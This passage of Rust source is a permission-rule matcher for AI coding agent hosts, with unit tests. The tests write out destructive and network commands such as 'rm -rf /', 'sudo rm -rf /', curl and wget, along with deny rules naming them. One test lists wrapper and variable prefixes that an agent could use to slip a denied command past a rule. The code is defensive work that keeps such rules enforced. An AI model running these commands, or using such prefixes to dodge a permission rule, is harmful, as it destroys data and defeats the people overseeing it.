/// it would let `{ ls` inherit an `ls` rule and turn a prompt into an
/// auto-approve.
fn strip_grammar_residue(segment: &str) -> &str {
    let mut rest = segment.trim();
    loop {
        // Only a standalone word is grammar. `!rm` is history expansion, not
        // negation, and `{foo` is a brace expansion, not a group.
        let stripped = match rest.split_once([' ', '\t']) {
            Some(("{" | "}" | "!" | "(" | ")", tail)) => tail,
            _ => return rest,
        };
        let next = stripped.trim_start();
        if next == rest {
            return rest;
        }
        rest = next;
    }
}

/// One space between words, line continuations elided.
///
/// Shares the lexer's word-boundary definition rather than
/// `str::split_whitespace()`, so a bare `\r` in a command never collapses into
/// a space.
///
/// A line continuation goes first: bash elides `\<newline>` entirely and joins
/// the words either side, so splitting on the newline alone would leave a
/// stray `\` in front of the command that no pattern matches. Only the LF
/// form: against CRLF the backslash escapes the `\r` and the `\n` still
/// terminates the command, in bash and in the lexer alike, so the words either
/// side are already separate segments.
fn normalize_command_text(text: &str) -> String {
    text.replace("\\\n", "")
        .split(is_word_boundary_whitespace)
        .filter(|part| !part.is_empty())
        .collect::<Vec<_>>()
        .join(" ")
}

/// Pattern forms:
/// - `*` → matches everything
/// - `prefix:*` or `prefix *` (trailing `*`, no other wildcards) → prefix match with word boundary
/// - `* suffix`, `pre * suf` → glob matching where `*` matches any sequence of characters
/// - `pattern` → exact match or prefix match (cmd must equal pattern or start with `{pattern} `)
pub(crate) fn command_matches_pattern(cmd: &str, pattern: &str) -> bool {
    let cmd_norm = normalize_command_text(cmd);
    let pattern_norm = normalize_command_text(pattern);
    let cmd = cmd_norm.as_str();
    let pattern = pattern_norm.as_str();

    // 1. Global wildcard
    if pattern == "*" {
        return true;
    }

    // 2. Trailing-only wildcard: fast path with word-boundary preservation
    //    Handles: "git push*", "git push *", "sudo:*"
    if let Some(p) = pattern.strip_suffix('*') {
        let prefix = p.trim_end_matches(':').trim_end();
        // Bug 2 fix: after stripping, if prefix is empty or just wildcards, match everything
        if prefix.is_empty() || prefix == "*" {
            return true;
        }
        // No other wildcards in prefix -> use word-boundary fast path
        if !prefix.contains('*') {
            return cmd == prefix || cmd.starts_with(&format!("{} ", prefix));
        }
        // Prefix still contains '*' -> fall through to glob matching
    }

    // 3. Complex wildcards (leading, middle, multiple): glob matching
    if pattern.contains('*') {
        return glob_matches(cmd, pattern);
    }

    // 4. No wildcard: exact match or prefix with word boundary
    cmd == pattern || cmd.starts_with(&format!("{} ", pattern))
}

/// Glob-style matching where `*` matches any character sequence (including empty).
///
/// Colon syntax normalized: `sudo:*` treated as `sudo *` for word separation.
fn glob_matches(cmd: &str, pattern: &str) -> bool {
    // Normalize colon-wildcard syntax: "sudo:*" -> "sudo *", "*:rm" -> "* rm"
    let normalized = pattern.replace(":*", " *").replace("*:", "* ");
    let parts: Vec<&str> = normalized.split('*').collect();

    // All-stars pattern (e.g. "***") matches everything
    if parts.iter().all(|p| p.is_empty()) {
        return true;
    }

    let mut search_from = 0;

    for (i, part) in parts.iter().enumerate() {
        if part.is_empty() {
            continue;
        }

        if i == 0 {
            // First segment: must be prefix (pattern doesn't start with *)
            if !cmd.starts_with(part) {
                return false;
            }
            search_from = part.len();
        } else if i == parts.len() - 1 {
            // Last segment: must be suffix (pattern doesn't end with *)
            if !cmd[search_from..].ends_with(*part) {
                return false;
            }
        } else {
            // Middle segment: find next occurrence.
            // Also accept end-of-string when the segment ends with whitespace — this
            // handles commands that terminate at the middle token without trailing args,
            // e.g. "git -C * diff:*" should match bare "git -C /path diff" (#1105).
            let remaining = &cmd[search_from..];
            if let Some(pos) = remaining.find(*part) {
                search_from += pos + part.len();
            } else {
                let trimmed = part.trim_end();
                if !trimmed.is_empty() && remaining.ends_with(trimmed) {
                    search_from += remaining.len();
                } else {
                    return false;
                }
            }
        }
    }

    true
}

fn split_compound_command(cmd: &str) -> Vec<&str> {
    split_for_permissions(cmd)
}

#[cfg(test)]
mod tests {
    use super::*;

    /// A deny rule in a shell wrapper's script behind a configured transparent
    /// prefix defers the command: the rewrite would reach that script.
    #[test]
    fn host_rules_gate_past_the_configured_transparent_prefixes() {
        use crate::core::{test_isolation, user_dirs};

        let tmp = test_isolation::tempdir();
        let home = tmp.path().join("home");
        let project = tmp.path().join("project");
        std::fs::create_dir_all(&project).expect("create project dir");
        std::fs::create_dir_all(home.join(".claude")).expect("create .claude dir");
        std::fs::write(
            home.join(".claude").join("settings.json"),
            r#"{ "permissions": { "deny": ["Bash(git push:*)"] } }"#,
        )
        .expect("write Claude settings");

        test_isolation::with_root(&home, || {
            let _entered = test_isolation::enter(&project);
            let config = user_dirs::config().expect("config dir");
            std::fs::create_dir_all(&config).expect("create config dir");
            // The control: without the prefix, `mywrap` is an ordinary command
            // and the deny rule is never reached.
            assert_eq!(
                HostRules::load(Host::Claude, None).verdict("mywrap bash -c 'git push origin'"),
                PermissionVerdict::Default
            );
            std::fs::write(
                config.join("config.toml"),
                "[hooks]\ntransparent_prefixes = [\"mywrap\"]\n",
            )
            .expect("write config");
            assert_eq!(
                HostRules::load(Host::Claude, None).verdict("mywrap bash -c 'git push origin'"),
                PermissionVerdict::Defer
            );
        });
    }

    /// Each host reads its own rule file and no other: a command is judged by
    /// its rule only on the host whose file holds it, and hosts with no rule
    /// source judge every command `Default`.
    #[test]
    fn each_host_reads_its_own_rules_and_no_other() {
        use crate::core::test_isolation;

        let tmp = test_isolation::tempdir();
        let home = tmp.path().join("home");
        let project = tmp.path().join("project");
        std::fs::create_dir_all(&project).expect("create project dir");
        for (dir, file, body) in [
            (
                ".claude",
                "settings.json",
                r#"{ "permissions": { "deny": ["Bash(rm:*)"] } }"#,
            ),
            (
                ".cursor",
                "cli-config.json",
                r#"{ "permissions": { "deny": ["Shell(curl)"] } }"#,
            ),
            (
                ".gemini",
                "settings.json",
                r#"{ "tools": { "confirmationRequired": ["run_shell_command(wget)"] } }"#,
            ),
            (
                ".factory",
                "settings.json",
                r#"{ "commandDenylist": ["chmod 777"] }"#,
            ),
        ] {
            std::fs::create_dir_all(home.join(dir)).expect("create host dir");
            std::fs::write(home.join(dir).join(file), body).expect("write host settings");
        }
        let commands = ["rm -rf x", "curl x", "wget x", "chmod 777 x"];
        let own = [
            (Host::Claude, Some(("rm -rf x", PermissionVerdict::Deny))),
            (Host::Cursor, Some(("curl x", PermissionVerdict::Deny))),
            (Host::Gemini, Some(("wget x", PermissionVerdict::Ask))),
            (Host::Droid, Some(("chmod 777 x", PermissionVerdict::Deny))),
            (Host::Codex, None),
            (Host::Trae, None),
            (Host::Vibe, None),
            (Host::Antigravity, None),
            (Host::OpenCode, None),
        ];

        test_isolation::with_root(&home, || {
            let _entered = test_isolation::enter(&project);
            for (host, rule) in own {
                let rules = HostRules::load(host, None);
                for cmd in commands {
                    let expected = match rule {
                        Some((ruled, verdict)) if ruled == cmd => verdict,
                        _ => PermissionVerdict::Default,
                    };
                    assert_eq!(rules.verdict(cmd), expected, "host {host:?}, command {cmd}");
                }
            }
        });
    }

    /// Every host reads its settings files through [`read_json`]: a host
    /// directory that is a regular file, or a file holding only a BOM and
    /// whitespace, judges every command as no file at all does, and a BOM
    /// before real JSON applies its rules. What a file RTK cannot parse costs
    /// stays each host's own.
    #[test]
    fn every_host_reads_its_settings_file_the_same_way() {
        use crate::core::test_isolation;

        const BOM: &str = "\u{feff}";
        let hosts = [
            (
                Host::Claude,
                ".claude",
                "settings.json",
                r#"{"permissions":{"deny":["Bash(rm:*)"]}}"#,
                PermissionVerdict::Deny,
                PermissionVerdict::Ask,
            ),
            (
                Host::Cursor,
                ".cursor",
                "cli-config.json",
                r#"{"permissions":{"deny":["Shell(rm)"]}}"#,
                PermissionVerdict::Deny,
                PermissionVerdict::Deny,
            ),
            (
                Host::Gemini,
                ".gemini",
                "settings.json",
                r#"{"tools":{"confirmationRequired":["run_shell_command(rm)"]}}"#,
                PermissionVerdict::Ask,
                PermissionVerdict::Ask,
            ),
            (
                Host::Droid,
                ".factory",
                "settings.json",
                r#"{"commandDenylist":["rm -rf"]}"#,
                PermissionVerdict::Deny,
                PermissionVerdict::Deny,
            ),
            (
                Host::OpenCode,
                ".config/opencode",
                "opencode.json",
                r#"{"permission":{"bash":{"rm *":"deny"}}}"#,
                PermissionVerdict::Deny,
                // Rules RTK cannot judge: it neither rewrites nor decides.
                PermissionVerdict::Defer,
            ),
        ];
        for (host, dir, file, rules, verdict, unparseable) in hosts {
            // The verdicts of `rm -rf x`, which the rules name, and of `ls`.
            let judge = |write: &dyn Fn(&std::path::Path)| {
                let tmp = test_isolation::tempdir();
                let (home, project) = (tmp.path().join("home"), tmp.path().join("project"));
                std::fs::create_dir_all(home.join(dir).parent().expect("host dir has a parent"))
                    .expect("create home");
                std::fs::create_dir_all(&project).expect("create project dir");
                write(&home);
                test_isolation::with_root(&home, || {
                    let _entered = test_isolation::enter(&project);
                    let rules = HostRules::load(host, None);
                    (rules.verdict("rm -rf x"), rules.verdict("ls"))
                })
            };
            let file_holding = |body: String| {
                move |home: &std::path::Path| {
                    std::fs::create_dir_all(home.join(dir)).expect("create host dir");
                    std::fs::write(home.join(dir).join(file), &body).expect("write settings");
                }
            };

            let nothing = judge(&|_| {});
            let not_a_dir = |home: &std::path::Path| {
                std::fs::write(home.join(dir), "regular file").expect("write file");
            };
            for (case, verdicts) in [
                (
                    "a regular file in place of the directory",
                    judge(&not_a_dir),
                ),
                ("a BOM", judge(&file_holding(BOM.to_string()))),
                (
                    "a BOM and whitespace",
                    judge(&file_holding(format!("{BOM}  \r\n"))),
                ),
            ] {
                assert_eq!(verdicts, nothing, "{host:?}: {case} holds no rule");
            }
            let ruled = judge(&file_holding(format!("{BOM}{rules}")));
            assert_eq!(
                ruled,
                (verdict, nothing.1),
                "{host:?}: a BOM before real JSON applies its rules"
            );
            assert_ne!(
                ruled, nothing,
                "{host:?}: control, the rule changes a verdict"
            );
            let (_, ls) = judge(&file_holding(format!("{BOM}{{")));
            assert_eq!(ls, unparseable, "{host:?}: a file RTK cannot parse");
        }
    }

    /// Project Gemini settings RTK cannot parse may hold a confirmation the
    /// global allow would skip: every command asks rather than falling back to
    /// the global file.
    #[test]
    fn gemini_asks_for_every_command_under_a_project_file_it_cannot_parse() {
        use crate::core::test_isolation;

        let tmp = test_isolation::tempdir();
        let (home, project) = (tmp.path().join("home"), tmp.path().join("project"));
        std::fs::create_dir_all(home.join(".gemini")).expect("create .gemini");
        std::fs::write(
            home.join(".gemini").join("settings.json"),
            r#"{"tools":{"allowed":["run_shell_command(git)"]}}"#,
        )
        .expect("write global settings");
        // The marker the project lookup stops at.
        std::fs::create_dir_all(project.join(".claude")).expect("create .claude");
        std::fs::create_dir_all(project.join(".gemini")).expect("create project .gemini");
        // The verdict of `git status` under a project file and
        // GEMINI_CLI_TRUST_WORKSPACE.
        let verdict = |project_settings: &str, workspace: Option<&str>| {
            std::fs::write(
                project.join(".gemini").join("settings.json"),
                project_settings,
            )
            .expect("write project settings");
            crate::core::user_env::with_vars(
                &[
                    ("GEMINI_CLI_TRUST_WORKSPACE", workspace),
                    ("GEMINI_RESTRICTED_MODE", None),
                ],
                || {
                    test_isolation::with_root(&home, || {
                        let _entered = test_isolation::enter(&project);
                        HostRules::load(Host::Gemini, None).verdict("git status")
                    })
                },
            )
        };
        assert_eq!(
            verdict("{}", None),
            PermissionVerdict::Default,
            "control: the global allow alone does not apply"
        );
        assert_eq!(
            verdict("{\n  // confirm git\n  \"tools\": {}\n}", None),
            PermissionVerdict::Ask
        );

        // A global file RTK cannot parse hides whether folder trust is on, so
        // every command asks, unless GEMINI_CLI_TRUST_WORKSPACE trusts the
        // folder: then the project file applies on its own.
        std::fs::write(home.join(".gemini").join("settings.json"), "{")
            .expect("break global settings");
        let project_allows = r#"{"tools":{"allowed":["run_shell_command(git)"]}}"#;
        assert_eq!(verdict(project_allows, None), PermissionVerdict::Ask);
        assert_eq!(
            verdict(project_allows, Some("true")),
            PermissionVerdict::Allow
        );
    }

    /// Gemini applies a project's settings only in a folder it trusts, and
    /// folder trust is on unless the global file turns it off. Where RTK
    /// cannot tell whether the folder is trusted, it allows no more than
    /// either file would.
    #[test]
    fn gemini_reads_a_project_file_only_where_gemini_trusts_the_folder() {
        use crate::core::test_isolation;

        let allows = r#"{"tools":{"allowed":["run_shell_command(git push)"]}}"#;
        let trust_off = r#"{"security":{"folderTrust":{"enabled":false}}}"#;
        let confirms_every_command = r#"{"tools":{"confirmationRequired":["run_shell_command"]}}"#;
        let trust_off_confirms = r#"{"security":{"folderTrust":{"enabled":false}},"tools":{"confirmationRequired":["run_shell_command"]}}"#;
        // The verdict of `git push` under a global file (`None`: no file), a
        // project file, GEMINI_CLI_TRUST_WORKSPACE and GEMINI_RESTRICTED_MODE.
        let verdict = |global: Option<&str>,
                       project: &str,
                       workspace: Option<&str>,
                       restricted: Option<&str>| {
            let tmp = test_isolation::tempdir();
            let (home, root) = (tmp.path().join("home"), tmp.path().join("project"));
            std::fs::create_dir_all(home.join(".gemini")).expect("create .gemini");
            if let Some(global) = global {
                std::fs::write(home.join(".gemini").join("settings.json"), global)
                    .expect("write global settings");
            }
            // The marker the project lookup stops at.
            std::fs::create_dir_all(root.join(".claude")).expect("create .claude");
            std::fs::create_dir_all(root.join(".gemini")).expect("create project .gemini");
            std::fs::write(root.join(".gemini").join("settings.json"), project)
                .expect("write project settings");
            crate::core::user_env::with_vars(
                &[
                    ("GEMINI_CLI_TRUST_WORKSPACE", workspace),
                    ("GEMINI_RESTRICTED_MODE", restricted),
                ],
                || {
                    test_isolation::with_root(&home, || {
                        let _entered = test_isolation::enter(&root);
                        HostRules::load(Host::Gemini, None).verdict("git push")
                    })
                },
            )
        };
        use PermissionVerdict::{Allow, Ask, Default};
        for (case, global, project, workspace, restricted, expected) in [
            (
                "distrusted, the project file is ignored",
                Some(allows),
                confirms_every_command,
                Some("false"),
                None,
                Allow,
            ),
            (
                "folder trust left on",
                Some("{}"),
                allows,
                None,
                None,
                Default,
            ),
            (
                "folder trust off",
                Some(trust_off),
                allows,
                None,
                None,
                Allow,
            ),
            (
                "folder trust off, the global file confirms",
                Some(trust_off_confirms),
                allows,
                None,
                None,
                Ask,
            ),
            (
                "no global file: folder trust is on",
                None,
                allows,
                None,
                None,
                Default,
            ),
            (
                "restricted mode",
                Some(trust_off),
                allows,
                None,
                Some("true"),
                Default,
            ),
            (
                "the environment distrusts",
                Some(trust_off),
                allows,
                Some("false"),
                None,
                Default,
            ),
            (
                "the environment trusts",
                None,
                allows,
                Some("true"),
                None,
                Allow,
            ),
            (
                "the environment trusts, the global file confirms",
                Some(confirms_every_command),
                allows,
                Some("true"),
                None,
                Ask,
            ),
            (
                "undecided, both files allow",
                Some(allows),
                allows,
                None,
                None,
                Allow,
            ),
            (
                "undecided, only the global file allows",
                Some(allows),
                "{}",
                None,
                None,
                Default,
            ),
            (
                "undecided, the project file confirms",
                Some(allows),
                confirms_every_command,
                None,
                None,
                Ask,
            ),
        ] {
            assert_eq!(
                verdict(global, project, workspace, restricted),
                expected,
                "{case}"
            );
        }
    }

    #[test]
    fn test_get_settings_paths_uses_the_resolved_claude_dir() {
        let project = PathBuf::from("/workspace/project");
        let profile = PathBuf::from("/profiles/work/.claude");

        let paths = get_settings_paths_from(Some(project.clone()), Some(profile.clone()));

        assert_eq!(
            paths,
            vec![
                project.join(CLAUDE_DIR).join(SETTINGS_JSON),
                project.join(CLAUDE_DIR).join(SETTINGS_LOCAL_JSON),
                profile.join(SETTINGS_JSON),
                profile.join(SETTINGS_LOCAL_JSON),
            ]
        );
    }

    #[test]
    fn test_get_settings_paths_without_a_claude_dir() {
        let project = PathBuf::from("/workspace/project");

        let paths = get_settings_paths_from(Some(project.clone()), None);

        assert_eq!(
            paths,
            vec![
                project.join(CLAUDE_DIR).join(SETTINGS_JSON),
                project.join(CLAUDE_DIR).join(SETTINGS_LOCAL_JSON),
            ]
        );
    }

    fn rules_from_files(files: &[(&str, Option<&str>)]) -> (Vec<String>, Vec<String>, Vec<String>) {
        let tmp = tempfile::tempdir().expect("tempdir");
        let paths: Vec<PathBuf> = files
            .iter()
            .map(|(name, content)| {
                let path = tmp.path().join(name);
                match content {
                    Some(content) => std::fs::write(&path, content).expect("write settings"),
                    // A directory in place of the file: it exists but cannot be read.
                    None => std::fs::create_dir(&path).expect("mkdir settings"),
                }
                path
            })
            .collect();
        load_permission_rules_from(&paths)
    }

    #[test]
    fn test_valid_settings_file_rules_apply() {
        let (deny, ask, allow) = rules_from_files(&[(
            "settings.json",
            Some(r#"{"permissions":{"deny":["Bash(git push *)"]}}"#),
        )]);
        assert_eq!(
            check_command_with_rules("git push origin main", &deny, &ask, &allow),
            PermissionVerdict::Deny
        );
        assert_eq!(
            check_command_with_rules("git status", &deny, &ask, &allow),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_unparseable_settings_file_fails_closed_to_ask() {
        let (deny, ask, allow) = rules_from_files(&[
            (
                "settings.json",
                Some(r#"{"permissions":{"deny":["Bash(git push *)"],}}"#),
            ),
            (
                "settings.local.json",
                Some(r#"{"permissions":{"allow":["Bash(git status)"]}}"#),
            ),
        ]);
        assert_eq!(
            check_command_with_rules("git push origin main", &deny, &ask, &allow),
            PermissionVerdict::Ask
        );
        assert_eq!(
            check_command_with_rules("git status", &deny, &ask, &allow),
            PermissionVerdict::Ask
        );
    }

    #[test]
    fn test_unreadable_settings_file_fails_closed_to_ask() {
        let (deny, ask, allow) = rules_from_files(&[("settings.json", None)]);
        assert_eq!(
            check_command_with_rules("git push origin main", &deny, &ask, &allow),
            PermissionVerdict::Ask
        );
    }

    #[test]
    fn test_unreadable_settings_file_keeps_other_files_deny_rules() {
        let (deny, ask, allow) = rules_from_files(&[
            ("settings.json", None),
            (
                "settings.local.json",
                Some(r#"{"permissions":{"deny":["Bash(rm *)"]}}"#),
            ),
        ]);
        assert_eq!(
            check_command_with_rules("rm -rf build", &deny, &ask, &allow),
            PermissionVerdict::Deny
        );
    }

    #[test]
    fn test_unparseable_settings_file_keeps_other_files_deny_rules() {
        let (deny, ask, allow) = rules_from_files(&[
            (
                "settings.json",
                Some(r#"{"permissions":{"deny":["Bash(git push *)"],}}"#),
            ),
            (
                "settings.local.json",
                Some(r#"{"permissions":{"deny":["Bash(rm *)"]}}"#),
            ),
        ]);
        assert_eq!(
            check_command_with_rules("rm -rf build", &deny, &ask, &allow),
            PermissionVerdict::Deny
        );
        assert_eq!(
            check_command_with_rules("git push origin main", &deny, &ask, &allow),
            PermissionVerdict::Ask
        );
    }

    #[test]
    fn test_missing_and_empty_settings_files_add_no_rules() {
        let tmp = tempfile::tempdir().expect("tempdir");
        let empty = tmp.path().join("settings.local.json");
        std::fs::write(&empty, "  \n").expect("write settings");
        let (deny, ask, allow) =
            load_permission_rules_from(&[tmp.path().join("settings.json"), empty]);
        assert!(deny.is_empty() && ask.is_empty() && allow.is_empty());
    }

    #[test]
    fn test_bom_only_settings_file_adds_no_rules() {
        let tmp = tempfile::tempdir().expect("tempdir");
        let bom_empty = tmp.path().join("settings.local.json");
        std::fs::write(&bom_empty, b"\xEF\xBB\xBF").expect("write settings");
        let (deny, ask, allow) = load_permission_rules_from(&[bom_empty]);
        assert!(deny.is_empty() && ask.is_empty() && allow.is_empty());

        let bom_whitespace = tmp.path().join("settings.json");
        std::fs::write(&bom_whitespace, b"\xEF\xBB\xBF   \r\n").expect("write settings");
        let (deny, ask, allow) = load_permission_rules_from(&[bom_whitespace]);
        assert!(deny.is_empty() && ask.is_empty() && allow.is_empty());
    }

    #[test]
    fn test_not_a_directory_settings_file_adds_no_rules() {
        let tmp = tempfile::tempdir().expect("tempdir");
        let file_path = tmp.path().join("not_a_dir");
        std::fs::write(&file_path, "regular file content").expect("write file");
        let settings_path = file_path.join("settings.json");
        let (deny, ask, allow) = load_permission_rules_from(&[settings_path]);
        assert!(deny.is_empty() && ask.is_empty() && allow.is_empty());
    }

    /// [`HostRules::claude_hook`] permits the fish wrap only when the scan saw
    /// every file and no deny entry. A path under a regular file, or a file
    /// holding nothing but a BOM and whitespace, hides no rule and must keep
    /// the scan attested; a file RTK could not read or parse must not.
    #[test]
    fn test_files_holding_no_rules_leave_the_settings_scan_attested() {
        let tmp = tempfile::tempdir().expect("tempdir");
        let dir = |name: &str| {
            let dir = tmp.path().join(name);
            std::fs::create_dir(&dir).expect("create dir");
            dir
        };
        let scan_of = |path: &std::path::Path| {
            let mut scan = SettingsScan::default();
            let rules = load_permission_rules_tracking(&[path.to_path_buf()], &mut scan);
            (rules, scan)
        };

        let not_a_dir = tmp.path().join(".claude");
        std::fs::write(&not_a_dir, "regular file content").expect("write file");
        let bom = dir("bom").join("settings.local.json");
        std::fs::write(&bom, b"\xEF\xBB\xBF").expect("write settings");
        let bom_whitespace = dir("bom_whitespace").join("settings.local.json");
        std::fs::write(&bom_whitespace, b"\xEF\xBB\xBF  \r\n").expect("write settings");
        for path in [not_a_dir.join("settings.json"), bom, bom_whitespace] {
            let (_, scan) = scan_of(&path);
            assert!(scan.every_file_read, "{} marked unread", path.display());
        }

        let unparseable = dir("unparseable").join("settings.json");
        std::fs::write(&unparseable, b"\xEF\xBB\xBF{").expect("write settings");
        let unreadable = dir("unreadable").join("settings.json");
        std::fs::create_dir(&unreadable).expect("create dir");
        for path in [unparseable, unreadable] {
            let (_, scan) = scan_of(&path);
            assert!(!scan.every_file_read, "{} marked read", path.display());
        }

        let bom_deny = dir("bom_deny").join("settings.json");
        std::fs::write(
            &bom_deny,
            b"\xEF\xBB\xBF{\"permissions\":{\"deny\":[\"Bash(rm *)\"]}}",
        )
        .expect("write settings");
        let ((deny, _, _), scan) = scan_of(&bom_deny);
        assert_eq!(deny, ["rm *"], "a BOM before rules dropped them");
        assert!(scan.every_file_read, "a BOM before rules marked unread");
        assert!(scan.any_deny_entry, "a BOM before rules hid the deny");
    }

    #[test]
    fn test_parse_bash_pattern() {
        assert_eq!(
            extract_bash_pattern("Bash(git push --force)"),
            "git push --force"
        );
        assert_eq!(extract_bash_pattern("Bash(*)"), "*");
        assert_eq!(extract_bash_pattern("Bash(sudo:*)"), "sudo:*");
        assert_eq!(extract_bash_pattern("Read(**/.env*)"), "Read(**/.env*)"); // unchanged
    }

    #[test]
    fn test_exact_match() {
        assert!(command_matches_pattern(
            "git push --force",
            "git push --force"
        ));
    }

    #[test]
    fn test_wildcard_colon() {
        assert!(command_matches_pattern("sudo rm -rf /", "sudo:*"));
    }

    #[test]
    fn test_no_match() {
        assert!(!command_matches_pattern("git status", "git push --force"));
    }

    #[test]
    fn test_deny_precedence_over_ask() {
        let deny = vec!["git push --force".to_string()];
        let ask = vec!["git push --force".to_string()];
        assert_eq!(
            check_command_with_rules("git push --force", &deny, &ask, &[]),
            PermissionVerdict::Deny
        );
    }

    #[test]
    fn test_non_bash_rules_ignored() {
        assert_eq!(extract_bash_pattern("Read(**/.env*)"), "Read(**/.env*)");

        // With empty rule sets, verdict is Default (not Allow).
        assert_eq!(
            check_command_with_rules("cat .env", &[], &[], &[]),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_empty_permissions() {
        // No rules at all → Default (ask), not Allow.
        assert_eq!(
            check_command_with_rules("git push --force", &[], &[], &[]),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_prefix_match() {
        assert!(command_matches_pattern(
            "git push --force origin main",
            "git push --force"
        ));
    }

    #[test]
    fn test_wildcard_all() {
        assert!(command_matches_pattern("anything at all", "*"));
        assert!(command_matches_pattern("", "*"));
    }

    #[test]
    fn test_no_partial_word_match() {
        // "git push --forceful" must NOT match pattern "git push --force".
        assert!(!command_matches_pattern(
            "git push --forceful",
            "git push --force"
        ));
    }

    #[test]
    fn test_extra_whitespace_still_matches() {
        assert!(command_matches_pattern("git  push", "git push"));
        assert!(command_matches_pattern("git\tpush origin", "git push"));
        assert!(command_matches_pattern(
            "git   push   --force",
            "git push --force"
        ));
    }

    #[test]
    fn test_extra_whitespace_deny_not_evaded() {
        let deny = vec!["git push".to_string()];
        assert_eq!(
            check_command_with_rules("git  push origin main", &deny, &[], &[]),
            PermissionVerdict::Deny
        );
    }

    #[test]
    fn test_extra_whitespace_preserves_word_boundary() {
        assert!(!command_matches_pattern(
            "git  push  --forceful",
            "git push --force"
        ));
        assert!(!command_matches_pattern("sudoedit /etc/hosts", "sudo:*"));
    }

    #[test]
    fn test_compound_command_deny() {
        let deny = vec!["git push --force".to_string()];
        assert_eq!(
            check_command_with_rules("git status && git push --force", &deny, &[], &[]),
            PermissionVerdict::Deny
        );
    }

    #[test]
    fn test_compound_command_ask() {
        let ask = vec!["git push".to_string()];
        assert_eq!(
            check_command_with_rules("git status && git push origin main", &[], &ask, &[]),
            PermissionVerdict::Ask
        );
    }

    #[test]
    fn test_compound_command_deny_overrides_ask() {
        let deny = vec!["git push --force".to_string()];
        let ask = vec!["git status".to_string()];
        assert_eq!(
            check_command_with_rules("git status && git push --force", &deny, &ask, &[]),
            PermissionVerdict::Deny
        );
    }

    #[test]
    fn test_quoted_operators_not_split() {
        // "&&" inside quotes must NOT cause a split — old naive splitter got this wrong
        let deny = vec!["git push --force".to_string()];
        assert_eq!(
            check_command_with_rules(r#"echo "git push --force && danger""#, &deny, &[], &[]),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_pipe_segments_checked() {
        let deny = vec!["rm -rf".to_string()];
        assert_eq!(
            check_command_with_rules("cat file | rm -rf /", &deny, &[], &[]),
            PermissionVerdict::Deny
        );
    }

    #[test]
    fn test_stderr_pipe_segments_checked() {
        let deny = vec!["rm -rf".to_string()];
        assert_eq!(
            check_command_with_rules("cat file |& rm -rf /", &deny, &[], &[]),
            PermissionVerdict::Deny
        );
    }

    #[test]
    fn test_ask_verdict() {
        let ask = vec!["git push".to_string()];
        assert_eq!(
            check_command_with_rules("git push origin main", &[], &ask, &[]),
            PermissionVerdict::Ask
        );
    }

    #[test]
    fn test_sudo_wildcard_no_false_positive() {
        // "sudoedit" must NOT match "sudo:*" (word boundary respected).
        assert!(!command_matches_pattern("sudoedit /etc/hosts", "sudo:*"));
    }

    // Bug 2: *:* catch-all must match everything
    #[test]
    fn test_star_colon_star_matches_everything() {
        assert!(command_matches_pattern("rm -rf /", "*:*"));
        assert!(command_matches_pattern("git push --force", "*:*"));
        assert!(command_matches_pattern("anything", "*:*"));
    }

    // Bug 3: leading wildcard — positive
    #[test]
    fn test_leading_wildcard() {
        assert!(command_matches_pattern("git push --force", "* --force"));
        assert!(command_matches_pattern("npm run --force", "* --force"));
    }

    // Bug 3: leading wildcard — negative (suffix anchoring)
    #[test]
    fn test_leading_wildcard_no_partial() {
        assert!(!command_matches_pattern("git push --forceful", "* --force"));
        assert!(!command_matches_pattern("git push", "* --force"));
    }

    // Bug 3: middle wildcard — positive
    #[test]
    fn test_middle_wildcard() {
        assert!(command_matches_pattern("git push main", "git * main"));
        assert!(command_matches_pattern("git rebase main", "git * main"));
    }

    // Bug 3: middle wildcard — negative
    #[test]
    fn test_middle_wildcard_no_match() {
        assert!(!command_matches_pattern("git push develop", "git * main"));
    }

    // Bug 3: middle wildcard at end-of-command (no trailing args) — #1105
    #[test]
    fn test_middle_wildcard_at_end_of_command() {
        // "git -C * diff:*" should match bare "git -C /path diff" (no trailing flags)
        assert!(command_matches_pattern(
            "git -C /path diff",
            "git -C * diff:*"
        ));
        // Must still match when there ARE trailing args
        assert!(command_matches_pattern(
            "git -C /path diff --stat",
            "git -C * diff:*"
        ));
        // Must NOT match a different subcommand
        assert!(!command_matches_pattern(
            "git -C /path status",
            "git -C * diff:*"
        ));
    }

    // Bug 3: multiple wildcards
    #[test]
    fn test_multiple_wildcards() {
        assert!(command_matches_pattern(
            "git push --force origin main",
            "git * --force *"
        ));
        assert!(!command_matches_pattern(
            "git pull origin main",
            "git * --force *"
        ));
    }

    // Integration: deny with leading wildcard
    #[test]
    fn test_deny_with_leading_wildcard() {
        let deny = vec!["* --force".to_string()];
        assert_eq!(
            check_command_with_rules("git push --force", &deny, &[], &[]),
            PermissionVerdict::Deny
        );
        assert_eq!(
            check_command_with_rules("git push", &deny, &[], &[]),
            PermissionVerdict::Default
        );
    }

    // Integration: deny *:* blocks everything
    #[test]
    fn test_deny_star_colon_star() {
        let deny = vec!["*:*".to_string()];
        assert_eq!(
            check_command_with_rules("rm -rf /", &deny, &[], &[]),
            PermissionVerdict::Deny
        );
    }

    /// Claude Code matches a deny or ask rule past any leading assignment and
    /// past a fixed set of wrappers, so a rule written for `git push` also
    /// stops the same command behind `HUSKY=0`, `timeout 30` or `command`.
    /// This is that table, row for row, with the host's documented verdict as
    /// the expected one — the first row is the control that always matched.
    #[test]
    fn test_deny_matches_past_assignments_and_wrappers() {
        let deny = vec!["git push *".to_string(), "rm *".to_string()];
        for cmd in [
            "git push origin main",
            "HUSKY=0 git push origin main",
            "FOO=bar rm -rf tmp/",
            "command git push",
            "builtin git push",
            "timeout 30 git push",
            "time git push",
            "nice git push",
            "nohup git push",
            "stdbuf -oL git push",
            "noglob git push",
            "xargs git push",
            // Several at once, as an agent that is trying writes them.
            "HUSKY=0 nohup timeout 30 git push origin main",
            // Values the env peel reads as one word: empty, and quoted with a
            // space inside.
            "FOO= git push",
            "FOO=\"a b\" git push",
            "FOO='a b' git push",
            // Shell prefixes that only run the next word, past the host's own
            // list: the command behind them is still `git push`.
            "env git push",
            "env FOO=1 git push",
            "exec git push",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &deny, &[], &[]),
                PermissionVerdict::Deny,
                "a deny rule for the command behind the prefix did not fire: {cmd}"
            );
        }
    }

    /// Words bash does not treat as assignments are the command, so peeling
    /// them would put a denied command where none runs. Each of these runs
    /// something other than `git push`. The quoted rows carry the denied text
    /// inside the value with more after it, so a peel that split the value at
